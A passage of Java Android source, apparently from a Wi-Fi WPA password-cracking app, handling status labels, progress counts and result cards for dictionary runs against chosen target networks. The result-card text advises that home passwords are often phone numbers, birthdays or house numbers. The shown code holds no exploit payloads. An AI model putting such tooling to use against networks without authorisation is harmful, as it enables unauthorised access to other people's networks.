     * <p>语义固定（任务书要求）：
     * 黄=当前操作/重点、绿=真实成功、红=真实错误、灰=未知/不可用。
     */
    /**
     * CrackPhaseView.Phase → 双语文案（含前缀符号）。
     *
     * <p>文案集中在这里而不是塞进 CrackPhaseView，原因：
     * <ol>
     *   <li>既有测试要求「状态文案走 L.s 双语」—— 这是契约，不能破坏；</li>
     *   <li>CrackPhaseView 保持无 Android 依赖，可离线单测。</li>
     * </ol>
     */
    private String phaseText(io.github.wlmosv_png.wpaforge.ui.CrackPhaseView.Phase p) {
        // 1.9.68：图标由 StatusIcons（Canvas 自绘）承担，文字里**不再带字符符号**
        // —— 否则会出现「小三角 + 大字」的临时拼接观感。
        if (p == null) return L.s("未开始", "Idle");
        switch (p) {
            case RUNNING:      return L.s("正在运行", "Running");
            case FINISHING:    return L.s("收尾中", "Finishing up");
            case PAUSED:       return L.s("已暂停", "Paused");
            case PREPARING:    return L.s("准备中", "Preparing");
            case VERIFIED:     return L.s("破解成功", "Cracked");
            case PROVEN_WRONG: return L.s("已证实密码错误", "Proven wrong");
            case NETWORK_FAIL:
            case UNCERTAIN:    return L.s("未命中", "No match");
            case ENV_ERROR:    return L.s("环境异常", "Environment error");
            case ABORTED:      return L.s("已停止", "Stopped");
            case IDLE:
            default:           return L.s("未开始", "Idle");
        }
    }



    /**
     * 状态图标尺寸（1.9.68）。
     *
     * <p>图标画布高度 = 主状态字号（22sp），与文字行高一致，
     * 既不会「小三角挂大字」，也不会「图标压着文字」。
     */
    private LinearLayout.LayoutParams stateIconParams(float density) {
        // 1.9.68：图标比主文字大一档（1.3×），解决「小三角挂大字」。
        // 用 sp→px 的同一倍率换算，保证任何字体缩放/ROM 下比例一致。
        float size = AmberTheme.FS_DISPLAY * 1.3f * density;
        int side = Math.round(size);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(side, side);
        lp.rightMargin = px(8);
        lp.gravity = Gravity.CENTER_VERTICAL;
        return lp;
    }

    /** 把状态图标换成对应种类，颜色跟随文字。 */
    private void applyStateIcon(io.github.wlmosv_png.wpaforge.ui.StatusIcons.Kind kind,
                                int color) {
        if (stateIconView == null) return;
        io.github.wlmosv_png.wpaforge.ui.StatusIcons.Kind k =
                kind == null ? io.github.wlmosv_png.wpaforge.ui.StatusIcons.Kind.DOT : kind;
        // 旧图标先换色后复用，避免每帧重建造成闪烁
        io.github.wlmosv_png.wpaforge.ui.StatusIcons prev =
                stateIconView.getDrawable() instanceof io.github.wlmosv_png.wpaforge.ui.StatusIcons
                        ? (io.github.wlmosv_png.wpaforge.ui.StatusIcons) stateIconView.getDrawable() : null;
        if (prev != null && prev.kind() == k) {
            prev.setTint(color);
            return;
        }
        stateIconView.setImageDrawable(new io.github.wlmosv_png.wpaforge.ui.StatusIcons(k, color));
    }

    private int crackPhaseColor(io.github.wlmosv_png.wpaforge.ui.CrackPhaseView.Tone tone) {
        if (tone == null) return AmberTheme.TEXT_DIM;
        switch (tone) {
            case ACCENT: return ACCENT;
            case WARN: return AmberTheme.WARN;
            case OK: return OK_GREEN;
            case DANGER: return DANGER;
            case NEUTRAL:
            default: return AmberTheme.TEXT_DIM;
        }
    }

    /**
     * 冷启动 / 重进页面时，把进度卡的数字从**队列任务**恢复（1.9.100）。
     *
     * <h3>用户看到的矛盾</h3>
     * 暂停态从进程外重新打开应用：任务卡写着「已试 8 / 2493」，
     * 而上面的大进度卡写着「已执行 —　/　总数 —」，右上角百分比是「—」。
     * 同一屏两组数字，一组有值一组没有 —— 用户不知道到底跑到哪。
     *
     * <h3>为什么是「恢复」而不是「计算」</h3>
     * 数字全部来自 {@code Task.completedCount()} 与 {@code dictSize}
     * （任务卡、进度卡、进度条本来就共用这一口径），这里只是把同一份权威
     * 搬进进度模型，不新增任何估算。
     *
     * <p>只在任务 id 变化时灌一次：任务内由 onProgress / onCursorState 实时更新，
     * 不能被这里覆盖回去。
     */
    private void seedProgressFromQueue() {
        io.github.wlmosv_png.wpaforge.audit.TaskQueue.Task t = runningTaskForProgress();
        if (t == null || t.id == null) return;
        if (t.id.equals(pgSeedTaskId)) return;
        pgSeedTaskId = t.id;
        pgDictSize = Math.max(0, t.dictSize);
        pgExec = Math.max(0, t.completedCount());
        pgExcluded = Math.max(0, t.excluded);
        pgPhase = 1;
        pgRecheck = t.recheckCount();
        /* 这里**只动模型**，不写视图。
         *
         * 1.9.100 实测踩到过：本方法可能被更早的 refreshQueue 调用到，
         * 那时 pageConnect 还没构建（countsLineView == null）——
         * renderCountsLine 直接 return，而 pgSeedTaskId 已经记下，
         * 之后真页面建好时反而不灌了，界面永远停在「已执行 — / 总数 —」。
         * 所以渲染交给 renderProgressCardState 每次统一做（幂等、便宜）。 */
    }

    /** 进度模型当前对应的任务 id（用于判断是否需要从队列重新灌数）。 */
    private String pgSeedTaskId = "";
    /** 进度模型当前归属的目标键 —— 换目标必须整体归零（1.9.115）。 */
    private String pgModelTargetKey = "";

    private void renderProgressCardState() {
        String text;
        int color;
        /* 状态**以队列为准**，服务是否存活只用来决定"能不能点开始"。
         *
         * <p>踩过的坑：`running || st == RUNNING` 里的 running 取自
         * {@code CrackService.isRunning()}，而那个标志在任务正常跑完后**仍然是 true**
         * （服务实例还活着，只有 STOPPED 才会置回 false）。
         * 结果就是——跑完了、去看别的字典、返回，界面又变回「运行中 100%」，
         * 用户在等一个永远不会来的结果。**跑完了是什么就该显示什么。** */
        boolean serviceRunning = CrackService.isRunning();
        TaskQueue.State st = currentQueueState();   // U2：唯一来源
        /* 先灌数、再统一渲染（1.9.100）。
         *
         * 顺序与位置都很关键：这里每次都会重画计数行与百分比，
         * 避免「页面还没构建时灌过一次，之后就再也不画」的死角。 */
        seedProgressFromQueue();
        renderCountsLine();
        {
            final int[] pair0 = progressPair();
            if (statPctView != null && pair0[1] > 0) {
                statPctView.setText(io.github.wlmosv_png.wpaforge.ui.CrackHud
                        .percentLabel(pair0[0], pair0[1]));
                statPctView.setTextColor(ACCENT);
            }
        }
        /*
         * 状态视觉统一（2026-11-02 收口）。
         *
         * 收口前 RUNNING / PAUSED / PENDING **共用同一个 ACCENT 色** ——
         * 扫一眼分不出「在跑」「停了」「还没开始」。现在按语义分三色 + 前缀符号：
         *   ▶ 运行中   ACCENT（主色，活跃）
         *   ‖ 已暂停   WARN  （琥珀偏暗，停住了但不是错）
         *   … 准备中   TEXT_DIM（过渡态，刻意弱化）
         * 结束态沿用 outcome 的颜色（命中绿 / 停止红 / 未命中灰）。
         */
        // **状态由 CrackPhaseView 派生**（2026-11-21 UI 专项）。
        //
        // 改造前只有 5 个粗粒度状态（暂停/运行/准备/结束语/空闲），
        // 用户看不到「这一条候选到底判成了什么」——
        // 网络级失败、未确定、环境错误在界面上长得一样。
        //
        // 现在用后端**已经存在**的 TaskQueue.State + CrackEngine.Verdict
        // 推出 11 个细分状态。**不伪造阶段**：v1.9.60 后端不产生
        // 「预检/隔离/已提交」这类事件，所以这里也不编这些状态。
        io.github.wlmosv_png.wpaforge.ui.CrackPhaseView.Phase phase =
                io.github.wlmosv_png.wpaforge.ui.CrackPhaseView.derive(
                        io.github.wlmosv_png.wpaforge.ui.CrackPhaseView.TaskQueueState.of(st),
                        finishingNow, lastCrackVerdict, lastCrackGrade,
                        !lastOutcomeLabel.isEmpty());
        // 文案走 L.s 双语（既有契约：状态文案必须双语且带前缀符号，
        // 让色盲/低对比环境下也能靠符号区分）。
        text = phaseText(phase);
        color = crackPhaseColor(phase.tone);

        /*
         * 结束态覆盖（2026-11-21 修复）。
         *
         * 旧实现：队列非 RUNNING/PAUSED/PENDING 且存在上轮结束语时，
         * **无条件**用一句 outcome 文案覆盖掉 11 种细分状态 ——
         * 「网络级失败 / 未确定 / 环境错误」这些本轮新增的表达
         * 在任务结束后立刻被压成「已结束 · 未命中」，改造价值被吃掉大半。
         *
         * 新规则：只在**没有具体 Verdict** 时才用 outcome 兜底。
         * 有 Verdict 就显示它的真实细分状态（PROVEN_WRONG / NETWORK_FAIL /
         * UNCERTAIN / ENV_ERROR …），因为那才是后端真正给出的结论。
         */
        boolean hasVerdictDetail = lastCrackVerdict != null
                && io.github.wlmosv_png.wpaforge.ui.CrackPhaseView
                        .concluded(phase);
        if (!hasVerdictDetail
                && st != TaskQueue.State.RUNNING && st != TaskQueue.State.PAUSED
                && st != TaskQueue.State.PENDING && !lastOutcomeLabel.isEmpty()) {
            text = lastOutcomeLabel;
            color = lastOutcomeColor;
        }
        if (stateBig != null) {
            stateBig.setText(text);
            stateBig.setTextColor(color);
        }
        if (stateIconView != null && phase != null) {
            // 图标与文字同色；尺寸按主字号统一缩放，不随状态变化。
            applyStateIcon(phase.icon, color);
        }
        // 阶段说明：来自 CrackPhaseView.hint（只描述已有事实）
        if (phaseHintView != null) {
            /* 1.9.69：技术性阶段说明不再上主屏（用户反馈「信息太密、看不懂」）。
             *
             * 但**空闲态例外**：那时统计行全被收起，卡片只剩一行大字，
             * 上方控件大、下方空白 → 上下失衡（用户截图）。这里给一句
             * 「下一步该做什么」的引导，把卡片配平，也顺手回答「现在该干嘛」。
             * 其余状态（运行/暂停/命中/停止）一律不显示解释性文案。 */
            boolean idle = (st != TaskQueue.State.RUNNING
                    && st != TaskQueue.State.PAUSED
                    && st != TaskQueue.State.PENDING
                    && lastOutcomeLabel.isEmpty());
            if (idle) {
                phaseHintView.setText(L.s("选好目标网络后，点下方「开始破解」",
                        "Pick a target, then tap Start"));
                phaseHintView.setVisibility(View.VISIBLE);
            } else {
                phaseHintView.setVisibility(View.GONE);
            }
        }
        // 持续输出信号：跑起来时状态大字自己呼吸（停下来立刻恢复，不留半透明）
        setRunPulse(st == TaskQueue.State.RUNNING);
        // 流光的快慢跟**实测**速度挂钩：单条越慢，光带扫得越慢（快慢看得见）
        if (connectProgress != null) {
            long perItem = Prefs.avgMsPerItem(this);
            connectProgress.setFlowPeriodMs(420L + (long) (perItem * 0.09));
        }
        /*
         * 空态收紧（2026-11-02 用户截图）。
         *
         * 「空闲 · 未开始」时，下面那两行（四列统计 + 速率/剩余）全是「—」，
         * 既没有信息又把卡片撑得很空。设计上应该**没数据就不占位**：
         * 有任务在跑、暂停中、或跑过至少一轮（有结论/有计数）时才显示。
         */
        boolean hasData = st == TaskQueue.State.RUNNING
                || st == TaskQueue.State.PAUSED
                || st == TaskQueue.State.PENDING
                || lastTested > 0
                || !lastOutcomeLabel.isEmpty()
                || lastTallyConfirmed > 0
                || lastTallyInconclusive > 0;
        if (countsLineView != null) {
            countsLineView.setVisibility(hasData ? View.VISIBLE : View.GONE);
        }
        if (statRowView != null) {
            /* 1.9.100：三格结论（破解成功 / 未命中 / 环境异常）只在**真有分布数据**时出现。
             *
             * 真机：暂停任务冷启动，计数行写着「已试 12 条 · 已确认错误 2 条 / 共 2493 条」，
             * 下面三格却是「— / — / —」—— 同一张卡两套口径，看着像没加载完。
             * 这三格的数字来自服务端 VerdictTally 回调，进程重启后确实没有；
             * 那就别摆三个破折号（与「没数据就不占位」同一原则）。 */
            boolean hasTally = lastTallyConfirmed > 0
                    || lastTallyInconclusive > 0
                    || !lastOutcomeLabel.isEmpty();
            statRowView.setVisibility(hasTally ? View.VISIBLE : View.GONE);
        }
        if (footRowView != null) {
            /* 1.9.100：暂停态没有实时速率，`footRow` 会一直挂着
             * 「速率 待测 / 剩余 待估」—— 用户读到的是「还没准备好」，
             * 而事实是「停了」。这一行只在**运行中**（有实时速率）或
             * 已有结论（显示最终口径）时才有意义，暂停/准备中一律收起。 */
            boolean footUseful = hasData
                    && st != TaskQueue.State.PAUSED
                    && st != TaskQueue.State.PENDING;
            footRowView.setVisibility(footUseful ? View.VISIBLE : View.GONE);
        }
        if (statPctView != null) {
            // 右上角的大数字同理：没数据时不摆一个「—」在那儿
            statPctView.setVisibility(hasData ? View.VISIBLE : View.GONE);
        }
        if (statSumView != null && !hasData) {
            statSumView.setVisibility(View.GONE);
        }
        if (breakdownView != null && !hasData) {
            // 未确定细分同样「没数据就不占位」；有数据时由 renderBreakdown 控制。
            breakdownView.setVisibility(View.GONE);
        }
        if (actionsHint != null) {
            /* 提示行必须和状态行说同一件事。
             *
             * <p>同类矛盾：上一版用服务存活来判 canStart，于是跑完那一刻
             * 状态行已经写「已结束 · 未命中」，提示行却还挂着「任务进行中」——
             * 同一张卡里两句话互相打脸。
             *
             * <p>现在按**队列事实**判；服务侧本来就有自我保护
             * （{@code startQueue()} 见 worker 还活着会拒绝并记一行日志），
             * 所以这里可以放行，不会真的开出两次任务。 */
            /* 1.9.100：提示行必须与按钮的实际可用性一致。
             *
             * 旧条件把 PAUSED 当成「可以开始」，但 syncButtons() 在
             * running||paused 时**禁用**「开始破解」—— 真机同屏出现
             * 「可以开始 · 开始前会先登记目标配置」+ 灰色的开始按钮。
             * 现在 PAUSED 单独给一句话，告诉用户真正可行的两条路。 */
            boolean canStart = st == null;
            actionsHint.setText(st == TaskQueue.State.PAUSED
                    ? L.s("已暂停 · 点「继续」接着跑，或点「停止」结束这一条",
                          "Paused · tap Resume to continue, or Stop to end this task")
                    : !canStart
                        ? L.s("任务进行中 · 可暂停或停止", "Task active · pause or stop")
                        : serviceRunning
                            ? L.s("上一轮还在收尾 · 现在点开始会排在它后面",
                                  "previous run is wrapping up; start will queue behind it")
                            : L.s("可以开始 · 开始前会先登记目标配置",
                                  "Ready · the target config is saved first"));
            actionsHint.setTextColor(AmberTheme.TEXT_FAINT);
        }
    }

    // ================================================================ 结算卡

    /**
     * 跑完之后给结论。
     *
     * <p>设计要点（用户提的"跑完还没出来，用户觉得是垃圾"）：
     *  1. **把"没中"当成一等公民**：它是一个正常、明确、可解释的结果，不是空状态；
     *  2. **三种"没中"必须分开**：全部有结论 ≠ 有 N 条无结论 ≠ 没跑完。
     *     跟判定链"宁可报不确定，也不报假成功"是同一条原则；
     *  3. **用本机真实战绩当依据**，而不是空口安慰；
     *  4. **给下一步**，并且允许放弃（不给退路，用户只会卸载）。
     */
    private void showResultCard(TaskQueue.Task task, String outcome) {
        if (resultCard == null || task == null) return;
        /* 主线程守卫：这个方法碰一堆 View，一旦被工作线程调到就是
         * CalledFromWrongThreadException。与其在调用方逐处小心，
         * 不如让它自己纠正 —— 只要不是在主线程，就转投过去。 */
        if (android.os.Looper.myLooper() != android.os.Looper.getMainLooper()) {
            final TaskQueue.Task t = task;
            final String o = outcome;
            ui.post(() -> showResultCard(t, o));
            return;
        }
        /* 多字典接力：文案必须由**真实计划状态**决定，不能让单字典的
         * 「换一本字典」覆盖正在进行的接力。
         *
         * 判据是 livePlan()（服务端活计划）的 state/index，不是"页面上有没有计划"——
         * 单字典模式下也可能存在别的目标的计划文件，那不该影响本卡。
         */
        {
            io.github.wlmosv_png.wpaforge.audit.DictPlan lp0 = livePlan();
            if (lp0 != null && !lp0.items.isEmpty()) {
                showPlanResultCard(task, outcome, lp0);
                return;
            }
        }
        if ("DONE_HIT".equals(outcome)) {
            resultCard.setVisibility(View.GONE);   // 命中已经有专门的命中卡
            return;
        }
        final int tested = task.testedThisRun;
        final int total = task.dictSize;
        final int inconclusive = task.missInconclusive;
        final String ssid = task.ssid == null ? "" : task.ssid;

        String title;
        int titleColor;
        if ("PAUSED".equals(outcome)) {
            title = L.s("试到第 " + Math.max(task.offset, tested) + " 条停了",
                    "Stopped at candidate " + Math.max(task.offset, tested));
            titleColor = ACCENT;
        } else if ("STOPPED".equals(outcome)) {
            title = L.s("已停止 · 试了 " + tested + " 条", "Stopped after " + tested);
            titleColor = AmberTheme.TEXT_DIM;
        } else if (tested == 0 && total > 0) {
            title = L.s("这本字典的候选都跑过了", "Every candidate here was already tried");
            titleColor = ACCENT;
        } else if (inconclusive > 0) {
            title = L.s("跑完了，但有 " + inconclusive + " 条没结论",
                    "Finished, but " + inconclusive + " had no verdict");
            titleColor = ACCENT;
        } else {
            title = L.s("这本字典里没有", "Not in this dictionary");
            titleColor = TEXT;      // 中性色：这是正常结果，不是错误
        }
        resultTitle.setText(title);
        resultTitle.setTextColor(titleColor);

        StringBuilder sub = new StringBuilder();
        sub.append(L.s("试了 " + tested + " 条", tested + " tried"));
        if (total > 0) sub.append(L.s(" · 这本共 " + total + " 条", " of " + total));
        sub.append(L.s(" · 用了 ", " \u00b7 took ")).append(fmtDuration(task.elapsedMs));
        resultSub.setText(sub.toString());

        // 「为什么」——这里必须说人话，而且优先用本机真实数据
        StringBuilder why = new StringBuilder();
        if ("PAUSED".equals(outcome)) {
            why.append(L.s("进度已经存下来了，点「继续」接着跑，不会从头再来。",
                    "Progress is saved \u2014 Resume continues from here."));
        } else if (tested == 0 && total > 0) {
            why.append(L.s("这本字典的候选以前都试过，所以这次没有可跑的新候选。"
                            + "\n换一本字典就行，已经跑过的不会重复跑。",
                    "All candidates in this dictionary were tried before, so there was nothing "
                            + "new to run. Just pick another dictionary \u2014 tried ones are skipped."));
        } else if (inconclusive > 0) {
            why.append(L.s("没结论 = 路由器没给出明确答复（信号弱、响应慢、或中途换过信道）。"
                            + "这些不算被排除，下次跑同一本会重新试它们。",
                    "No verdict means the router gave no clear answer (weak signal, slow reply, "
                            + "or a channel change). These are NOT ruled out and will be retried."));
        } else {
            why.append(L.s("破解是逐条试，试完没有就是没有 —— 这不是故障。"
                            + "\n家用密码最常见的是手机号、生日、门牌，这些大多不在这本字典里。",
                    "Cracking is one candidate at a time: exhausted means exhausted. "
                            + "Home passwords are usually a phone number, birthday or house "
                            + "number \u2014 most of those are not in this list."));
            String rec = localTrackRecord();
            if (!rec.isEmpty()) why.append("\n").append(rec);
            String top = topHitDictName();
            if (!top.isEmpty()) {
                why.append("\n").append(L.s("本机命中最多的是「" + top + "」—— 换这本通常更划算",
                        "Most hits on this device came from \"" + top + "\" \u2014 usually a better bet"));
            }
        }
        io.github.wlmosv_png.wpaforge.audit.TriedSet tried = triedForCurrentTarget();
        if (tried.size() > 0) {
            why.append("\n").append(L.s("本网络累计已排除 " + tried.size() + " 条（下次不会重复跑）",
                    tried.size() + " candidates ruled out on this network so far"));
        }
        if (!lastRestoreSummary.isEmpty()) {
            why.append("\n").append(L.s("收尾完成 · 原来的网络已写回（", "Wrap-up done \u00b7 previous network restored (")
                    + lastRestoreSummary + L.s("）", ")"));
        }
        resultWhy.setText(why.toString());

        resultActions.removeAllViews();
        resultActions.addView(actionButton(L.s("填线索", "Add hints"),
                AmberTheme.BTN_PRIMARY, 0, v -> {
                    hideResultCard();
                    showSeedDialog();
                }));
        resultActions.addView(actionButton(L.s("换字典", "Bigger dict"),
                AmberTheme.BTN_SECONDARY, 8, v -> {
                    hideResultCard();
                    showDictSource();
                }));
        resultActions.addView(actionButton(L.s("先算了", "Leave it"),
                AmberTheme.BTN_NEUTRAL, 8, v -> hideResultCard()));

        resultCardTaskId = task.id;
        resultCard.setVisibility(View.VISIBLE);
        // 候选区还留着最后一条 —— 标题换成陈述事实的词，明确告诉用户已经结束。
        // 刻意不用「完成」：没找到不算完成，用「最后尝试」只说发生过什么。
        if (candLabel != null) {
            candLabel.setText(L.s("最后尝试", "LAST TRIED"));
        }
    }

    /**
     * 多字典接力的结算卡：**每一句都由真实计划/任务状态推出**。
     *
     * <p>状态映射（调用时机：本本任务已结束、计划已 apply 完成）：
     * <ul>
     *   <li>{@code RUNNING} → 计划已前进到下一本 → 「当前字典已完成，正在准备下一本」
     *       （**明确不说"正在执行"**：此刻下一本还没接管）。</li>
     *   <li>{@code PAUSED} → 「计划已暂停」+ 继续入口。</li>
     *   <li>{@code BLOCKED}/{@code ERROR} → 如实说被阻塞/出错，**不伪装成完成**。</li>
     *   <li>终态（{@code DONE_HIT}/{@code DONE_MISS}/{@code STOPPED}）→ 「多字典计划已完成」+ 最终统计。</li>
     * </ul>
     */
    private void showPlanResultCard(TaskQueue.Task task, String outcome,
            io.github.wlmosv_png.wpaforge.audit.DictPlan lp) {
        final int total = lp.items.size();
        final int idx = Math.max(1, Math.min(lp.displayIndex(), total));
        final String nextName = (lp.index + 1 < lp.items.size())
                ? lp.items.get(lp.index + 1).name : "";
        final String justName = task.dictName == null ? "" : task.dictName;

        // 状态 → 语义 → 文案：全部在 PlanResultHint（纯函数）里，界面只填空。
        final io.github.wlmosv_png.wpaforge.audit.PlanResultHint.Kind kind =
                io.github.wlmosv_png.wpaforge.audit.PlanResultHint.kindOf(lp);

        resultTitle.setText(io.github.wlmosv_png.wpaforge.audit.PlanResultHint.title(kind));
        int titleColor;
        switch (kind) {
            case DONE_HIT:  titleColor = OK_GREEN; break;
            case PAUSED:    titleColor = AmberTheme.WARN; break;
            case BLOCKED:
            case ERROR:     titleColor = DANGER; break;
            case PREPARING_NEXT: titleColor = ACCENT; break;
            default:        titleColor = AmberTheme.TEXT; break;
        }
        resultTitle.setTextColor(titleColor);
        resultSub.setText("");

        resultWhy.setText(io.github.wlmosv_png.wpaforge.audit.PlanResultHint.why(
                kind, idx, total, nextName,
                CrackService.lastSkippedConfirmed(), CrackService.lastSkippedUndetermined()));

        resultActions.removeAllViews();
        if (io.github.wlmosv_png.wpaforge.audit.PlanResultHint.isTerminalKind(kind)) {
            resultActions.addView(actionButton(L.s("\u77e5\u9053\u4e86", "Got it"),
                    AmberTheme.BTN_PRIMARY, 0, v -> hideResultCard()));
        } else {
            if (io.github.wlmosv_png.wpaforge.audit.PlanResultHint.isAbnormalKind(kind)
                    || kind == io.github.wlmosv_png.wpaforge.audit.PlanResultHint.Kind.PAUSED) {
                resultActions.addView(actionButton(L.s("\u7ee7\u7eed", "Resume"),
                        AmberTheme.BTN_PRIMARY, 0, v -> {
                            hideResultCard();
                            CrackService.start(MainActivity.this);
                        }));
            } else {
                resultActions.addView(actionButton(L.s("\u6682\u505c", "Pause"),
                        AmberTheme.BTN_SECONDARY, 0, v -> {
                            hideResultCard();
                            if (crackService != null) crackService.pause();
                        }));
            }
            resultActions.addView(actionButton(L.s("\u505c\u6b62\u8ba1\u5212", "Stop plan"),
                    AmberTheme.BTN_NEUTRAL, 8, v -> {
                        hideResultCard();
                        onStopClicked();
                    }));
        }

        resultCardTaskId = task.id;
        resultCard.setVisibility(View.VISIBLE);
        if (candLabel != null) {
            candLabel.setText(L.s("\u6700\u540e\u5c1d\u8bd5", "LAST TRIED"));
        }
    }

    /**
     * 结算卡上的按钮（**等宽单行**）。
     *
     * <p>**为什么要有这个工厂**：`AmberTheme.action()` 造出来的 Button
     * 是没有 layoutParams 的，直接 `(LinearLayout.LayoutParams) b.getLayoutParams()`
     * 拿到 null，再写 leftMargin 就 NPE。线上日志抓到过这个崩
     * （`showResultCard` 抛 NullPointerException → 结果卡没出来，
     * 界面永远停在"收尾中"，看起来就是卡死）。
     * 所以这里永远新建一套 LP 再挂上去。
     *
     * <p>**为什么是 weight=1**：三个按钮都按内容宽度排（WRAP_CONTENT）时，
     * 最右边那个会被挤窄 —— 文字折成两行、高度比另外两个高一截，整行是歪的。
     * 等宽 + `setSingleLine(true)` 后，同一行的按钮必然等高、不折行
     * （文案也要相应精简，见调用点）。
     */
    private Button actionButton(String label, int kind, int leftMarginDp,
                                android.view.View.OnClickListener l) {
        Button b = AmberTheme.action(this, dp, label, kind);
        b.setSingleLine(true);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        lp.leftMargin = px(leftMarginDp);
        b.setLayoutParams(lp);
        b.setOnClickListener(l);
        return b;
    }

    /* ─────────── 1.9.69 统一进度模型（所有进度控件只读这几个字段）───────────
     *
     * 用户验收标准：进度百分比、进度条、剩余时间必须完全一致。
     * 做法是**只在这里算一次**，别处一律读结果：
     *   · pgExec   已执行（执行游标，P 坐标；= 真正跑过多少条）
     *   · pgExcluded 已排除（DIRECT 边界；= 有证据判错的条数）
     *   · pgRecheck 待复验（有尝试但没拿到有效结论，下次会再试）
     *   · pgDictSize 字典总条数（唯一分母）
     *   · pgPhase/pgPhaseTotal/pgPhaseDone 当前阶段（1 第一轮 / 2 复验轮）
     */
    private int pgExec = 0;
    private int pgExcluded = 0;
    private int pgRecheck = 0;
    private int pgPhase = 1;
    private int pgPhaseTotal = 0;
    private int pgPhaseDone = 0;
    private int pgDictSize = 0;
    private int pgHit = 0;
    private int pgNoMatch = 0;   // 1.9.69：实时「未命中」（跑一条 +1）

    /** 从任务对象 + 引擎回调同步模型字段（纯赋值，不算数、不碰 View）。 */
    private void syncProgressModel(int liveTested) {
        /* 模型必须绑定**目标**（1.9.115）。
         *
         * 这些 pg* 字段是整页共用的单例：换目标后如果不清，进度卡就把
         * 上一个目标的「已执行 / 总数 / 排除」继续画在新目标名下
         * （真机实测：切到一条任务都没有的网络，仍显示「已试 7 / 1,944」）。
         *
         * 判据只看「目标键变没变」：
         *   · 变了 → 全部归零，等新目标自己的任务来灌；
         *   · 没变 → 按任务走（含任务结束后的结论保留）。
         */
        final String key = currentTargetKey();
        if (!key.equals(pgModelTargetKey)) {
            pgModelTargetKey = key;
            pgSeedTaskId = "";
            pgDictSize = 0;
            pgExec = 0;
            pgExcluded = 0;
            pgPhase = 1;
            pgPhaseDone = 0;
            pgPhaseTotal = 0;
            pgRecheck = 0;
            pgHit = 0;
        }
        io.github.wlmosv_png.wpaforge.audit.TaskQueue.Task t = runningTaskForProgress();
        if (t != null) {
            pgExec = Math.max(pgExec, t.completedCount());   // 只增不减，避免过期快照回退
            pgRecheck = Math.max(0, t.recheckCount());
            pgPhase = t.phase;
            if (t.dictSize > 0) pgDictSize = t.dictSize;
            pgHit = t.state == io.github.wlmosv_png.wpaforge.audit.TaskQueue.State.DONE_HIT ? 1 : 0;
        }
        // 「已排除」改用服务端实时计数（TriedSet.size），不再拿 offset（位置）当条数。
        pgExcluded = Math.max(0, io.github.wlmosv_png.wpaforge.CrackService.lastExcludedCount());
        if (pgPhase == 2 && pgPhaseTotal > 0) {
            // 复验轮的“已执行”按阶段算，别把第一轮的条数又加一遍
            pgExec = Math.max(0, pgPhaseDone);
        }
    }

    /** 当前阶段 {done, total} —— 进度条 / 百分比 / 剩余时间共用这一对。 */
    /**
     * 进度条的 {done, total} —— **唯一口径**（1.9.69 续跑专项）。
     *
     * <h3>为什么不能按阶段各自算</h3>
     * 旧写法在复验轮返回 {@code {phaseDone, phaseTotal}}，而 phaseDone 从 0 起 →
     * 第一轮刚跑完的 100% 会**掉回 0%**（用户看到「进度倒退」/「错误 100%」）。
     *
     * <h3>现在的定义（单调不减）</h3>
     * <pre>
     *   第一轮：done = execCursor,        total = dictSize
     *   复验轮：done = dictSize + phaseDone, total = dictSize + phaseTotal
     * </pre>
     * 复验轮是**追加**在字典之后的第二阶段，所以整体分母加上复验条数；
     * 这样进度只会往前走，永远不会倒退，也不会出现「首轮完成即 100% 但其实还要复验」。
     * 阶段内部进度（复验 a/b）另由 {@link #renderCountsLine()} 的 phaseTag 表达。
     */
    private int[] progressPair() {
        final int dict = Math.max(0, pgDictSize);
        if (pgPhase == 2 && pgPhaseTotal > 0) {
            return new int[]{dict + Math.max(0, pgPhaseDone), dict + pgPhaseTotal};
        }
        return new int[]{Math.max(0, pgExec), dict};
    }

    /** 「已试 / 已排除 / 待复验 / 共」四个数 —— 唯一渲染点（1.9.69）。 */
    private void renderCountsLine() {
        if (countsLineView == null) return;
        int total = pgDictSize > 0 ? pgDictSize : Math.max(0, lastTotal);
        String phaseTag = pgPhase == 2
                ? L.s("（复验轮 " + pgPhaseDone + "/" + pgPhaseTotal + "）",
                      " (recheck " + pgPhaseDone + "/" + pgPhaseTotal + ")")
                : "";
        countsLineView.setText(L.f("已试 %s 条 · 已确认错误 %s 条 / 共 %s 条%s",
                "tried %s · ruled out %s / of %s%s",
                io.github.wlmosv_png.wpaforge.ui.CrackHud.thousands(pgExec),
                io.github.wlmosv_png.wpaforge.ui.CrackHud.thousands(pgExcluded),
                io.github.wlmosv_png.wpaforge.ui.CrackHud.thousands(total),
                phaseTag));
    }

    /** 当前 RUNNING 的任务 —— **进度口径的唯一来源**（1.9.69）。
     *
     * <p>进度卡、进度条、任务卡三处显示「已试多少 / 共多少」时都从这里取，
     * 数字由 {@code Task.completedCount()} 统一算出，分母固定 {@code dictSize}。
     * 没有在跑的任务（空闲 / 已结束）返回 {@code null}，调用方退回实时回调值。
     */
    private io.github.wlmosv_png.wpaforge.audit.TaskQueue.Task runningTaskForProgress() {
        try {
            /* 1.9.115：同样收敛到「本目标」。
             *
             * 旧实现遍历整条队列 —— 进度卡（百分比 / 已执行 / 总数）会显示
             * **别的网络**那条任务的数字，而顶部写的是当前网络。
             * 这是「同屏两组数字互相打架」的又一个来源。 */
            return liveQueueTaskForTarget(currentTargetKey());
        } catch (Throwable ignored) {
            // 展示用辅助：任何异常都不该影响破解主流程
            return null;
        }
    }

    private void hideResultCard() {
        if (resultCard != null) resultCard.setVisibility(View.GONE);
        /* **不重置候选区标题**。
         * 之前这里会把标题改回「当前候选」，于是用户点「先算了」之后，
         * 一张写着"已结束 · 未命中"的卡下面挂着"当前候选"——两句话打架。
         * 标题只由 startConnect（开跑）和 showResultCard（结束）两处决定。 */
    }

    /**
     * 本机**命中最多的那本字典**。
     *
     * <p>从历史记录里数出来（命中的记录带 dictName），用于在"没中"时给一条
     * **可执行的**建议 —— 而不是只说"再试试别的"。数据本来就在盘上，不用新增存储。
     *
     * @return 形如 {@code 01 内置弱口令常用（57 次）}；样本太少返回空串
     */
    private io.github.wlmosv_png.wpaforge.audit.HistStore.Summary histSummary;
    private long histSummaryAt = 0L;

    /**
     * 历史统计（带缓存）。
     *
     * <p>**不解密**：走 {@code HistStore.summary()} —— 只解析前 8 列。
     * 之前这里调了两次 {@code load()}，而 load 会对每条命中记录走一次
     * Keystore 解密（用户 107 条命中 = 200+ 次），弹窗因此卡一下。
     * 缓存 30 秒，避免反复读盘。
     */
